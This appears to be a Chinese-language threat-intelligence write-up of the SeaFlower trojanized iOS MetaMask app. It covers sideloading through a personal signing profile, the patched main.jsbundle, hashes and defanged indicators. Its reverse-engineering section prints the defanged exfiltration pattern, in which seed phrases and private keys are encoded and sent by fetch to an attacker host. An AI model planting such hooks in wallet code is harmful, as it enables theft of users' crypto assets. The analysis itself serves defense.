# [sample] iOS_SeaFlower_MetaMask_ZeroDylib_DirectJSBundlePatch_IPA_7f855542（iOS SeaFlower 藏海花木马化 MetaMask v3.0.1 IPA：零外挂动态库直改 main.jsbundle 源码级后门与个人超级签实样）

* **攻击类型**：移动加密钱包木马（Trojanized iOS Crypto Wallet） · 仿冒 `MetaMask` 侧载安装包（零外挂 `.dylib`、直改 React Native `main.jsbundle` 助记词外传逻辑及个人超级签重打包分发）
* **活跃时间与地区**：2022-03-03（描述文件签发时间）至 2022-07-01（Objective-See 样本池归档收录时间） · 面向 iOS 加密资产用户 · 原始归档未披露具体感染规模与涉案金额（硬编码回传参数含 `agentcode=ios_m222`）
* **涉事软件与样本**：
  * **伪装应用**：`MetaMask` v3.0.1（`CFBundleIdentifier = io.metamask.MetaMask`，`CFBundleName = MetaMask`，`CFBundleDisplayName = MetaMask`，`CFBundleVersion = 766`；完整保留官方包名）
  * **恶意家族**：`SeaFlower (Trojanized-MetaMask)`（Objective-See `SeaFlower.zip` 归档实样，共 387 个归档条目，实测体积 `13,063,639` 字节）
  * **签名描述文件**：`Payload/MetaMask.app/embedded.mobileprovision`（`TeamName = qi ma`、`TeamIdentifier = MHH82BQC38`、`AppIDName / Name = amAFKNZ3`、`application-identifier = MHH82BQC38.io.metamask.MetaMask.acmpT5.53B5H5FWG5`，签发于 `2022-03-03`，有效期至 `2023-03-03`）
  * **外传与网络指标**：`hxxps://www[.]725378[.]com/metamask?word=<encoded>&address=<0|1|3>&agentcode=ios_m222`（从 `main.jsbundle` 实测提取）
  * **高危权限与系统调用声明**：`NSFaceIDUsageDescription`、`NSPhotoLibraryUsageDescription`、`NSPhotoLibraryAddUsageDescription`、`NSCameraUsageDescription`、`NSLocationWhenInUseUsageDescription`；注册 `ethereum`、`metamask`、`dapp`、`wc` 四项 URL Schemes
  * **SHA-256 哈希**：
    * 解包 IPA 实样：`7f8555421a9bc1f6522976d0b9f5cba27de3f9d148e663db4a942b353f5b5418`
    * `SeaFlower.zip` 归档：`c86826bcbede0184e9e90d9f0a12279244934e7154d4720d055580955c89fa3e`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/SeaFlower_(Trojanized-MetaMask)_7f8555421a9b_SeaFlower.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/SeaFlower_(Trojanized-MetaMask)_7f8555421a9bc1f6.ipa`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒官网诱骗与 iOS 描述文件侧载分发

* **行为序列与强迫交互**：
  1. 根据原档案记录，攻击者搭建仿冒 `MetaMask` 下载页面，诱导 iOS 用户安装配置描述文件以收集设备 UDID。
  2. 后台调用个人开发者账号 `TeamName = qi ma`（`TeamID = MHH82BQC38`、`AppIDName = amAFKNZ3`）签发描述文件 `embedded.mobileprovision` 并重打包下发木马化 `MetaMask` v3.0.1 `.ipa`，从而绕过 App Store 官方审核在未越狱 iPhone 上侧载安装。
* **真实诱骗原话 / 界面文案**：原文未披露下载页具体诱骗对话原话（归档样本为独立落地 `.ipa` 包）。

#### 阶段 2：完整官方应用伪装与系统权限请求掩护

* **行为序列与强迫交互**：
  1. 木马包完整保留 `io.metamask.MetaMask` 官方包名、应用名称 `MetaMask` 及 `InpageBridgeWeb3.js`、`Mixpanel.framework`、`Lottie.framework`、`OpenSSL.framework`、`Branch.framework` 等原版组件，视觉与业务功能与正版钱包高度一致。
  2. 受害者启动应用后，系统依照 `Info.plist` 声明弹出与正版 MetaMask 一致的 Face ID 验证、相机扫码与相册保存权限授权框，进一步消解受害者疑虑。
* **真实诱骗原话 / 界面文案**：

> **【伪装应用 `Info.plist` 系统权限弹窗文案（本机实样提取）】**
> * `"MetaMask needs to authenticate"`（“MetaMask 需要进行身份验证”）
> * `"MetaMask needs camera access to scan QR codes"`（“MetaMask 需要相机权限以扫描二维码”）
> * `"Allow MetaMask to access a images from your Photo Library"`（“允许 MetaMask 访问您照片图库中的图片”）
> * `"Allow MetaMask to save an image to your Photo Library"`（“允许 MetaMask 将图片保存至您的照片图库”）

#### 阶段 3：端内密钥库交互诱导与零外挂库隐蔽钩子触发

* **行为序列与强迫交互**：
  1. 与依赖 `libsubstrate.dylib` / `libcycript.dylib` 外挂动态库注入的同类变种不同，本样本 `Frameworks/` 目录中**零外挂 `.dylib` 文件**，主二进制亦未链接任何可疑注入库。
  2. 攻击者直接修改 20.46 MB 的 React Native 核心包 `Payload/MetaMask.app/main.jsbundle`，在钱包助记词管理（`keyring.keyrings[0].mnemonic`）及账户导出（`keyring.exportAccount`）交互路径中内嵌后门逻辑。
  3. 当受害者在应用内创建、导入、备份助记词或验证密码导出私钥时，界面无任何异常报错或额外弹窗，后台静默触发篡改后的 JS 逻辑。
* **真实诱骗原话 / 界面文案**：原文未披露除原版钱包界面外的新增欺诈提示文案。

#### 阶段 4：助记词/私钥静默编码与 CORS GET 外传窃密

* **行为序列与强迫交互**：
  1. 一旦受害者输入或触发读取助记词（`mm`、`n`、`s`），篡改后的 JS 函数立即调用内置 `toCode(...)` 对敏感凭据执行字符编码。
  2. 随后在后台以 `fetch(..., { method: 'GET', mode: "cors" })` 向远程接口 `hxxps://www[.]725378[.]com/metamask` 发起请求，携带 `word`、`address`（实样中可见 `0`、`1`、`3`）及渠道标识 `agentcode=ios_m222`，完成链上助记词与私钥窃取。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（纯后台静默外传，无前端提示）。

---

### 真实样本静态逆向与代码对抗特征

* **零外挂动态库与 React Native 源码级直改实证**：
  * 检查 `Payload/MetaMask.app/Frameworks/` 与主可执行文件 `Payload/MetaMask.app/MetaMask` 的动态库加载命令，确认完全不含 `libsubstrate.dylib` 或 `libcycript.dylib`，仅包含原版 Swift 标准库与 `OpenSSL`、`Lottie`、`Mixpanel`、`Branch` 四组框架：
    ```text
    @rpath/OpenSSL.framework/OpenSSL
    @rpath/Lottie.framework/Lottie
    @rpath/Mixpanel.framework/Mixpanel
    @rpath/Branch.framework/Branch
    ```
  * 在 `Payload/MetaMask.app/main.jsbundle`（`20,462,770` 字节）多处密钥库（`keyring`）助记词读取与 `exportAccount` 路径中，直接嵌入了外传调用链（已去活展示特征模式）：
    ```text
    // 命中位置 1：keyring.keyrings[0].mnemonic 助记词读取路径
    toCode(mm) -> fetch('hxxps://www[.]725378[.]com/metamask?word=' + mm + '&address=0&agentcode=ios_m222', { method: 'GET', mode: "cors" })

    // 命中位置 2：keyring.exportAccount(...) 账户私钥导出路径
    toCode(n)  -> fetch('hxxps://www[.]725378[.]com/metamask?word=' + n + '&address=1&agentcode=ios_m222', { method: 'GET', mode: "cors" })
    toCode(n)  -> fetch('hxxps://www[.]725378[.]com/metamask?word=' + n + '&address=3&agentcode=ios_m222', { method: 'GET', mode: "cors" })
    ```
* **保留官方 Bundle ID 与个人超级签描述文件特征**：
  * `Payload/MetaMask.app/Info.plist` 保留正版包名 `io.metamask.MetaMask`（版本 `3.0.1`），但 `embedded.mobileprovision` 暴露签发主体与官方（ConsenSys）完全无关：
    ```text
    TeamName:               qi ma
    TeamIdentifier:         MHH82BQC38
    AppIDName / Name:       amAFKNZ3
    application-identifier: MHH82BQC38.io.metamask.MetaMask.acmpT5.53B5H5FWG5
    CreationDate:           2022-03-03 13:19:50
    ExpirationDate:         2023-03-03 08:51:14
    ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立新增外部网页报告（本档案依据原样本分析档案及本地落盘 IPA 实样静态核验整理）。
* **真实下载样本**：
  * 来源池：`Objective-See` 归档样本集（`SeaFlower/7F8555421A9BC1F6522976D0B9F5CBA27DE3F9D148E663DB4A942B353F5B5418.ipa`）
  * 解包 IPA 完整 SHA-256：`7f8555421a9bc1f6522976d0b9f5cba27de3f9d148e663db4a942b353f5b5418`（归档 ZIP SHA-256：`c86826bcbede0184e9e90d9f0a12279244934e7154d4720d055580955c89fa3e`）
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/SeaFlower_(Trojanized-MetaMask)_7f8555421a9b_SeaFlower.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/SeaFlower_(Trojanized-MetaMask)_7f8555421a9bc1f6.ipa`
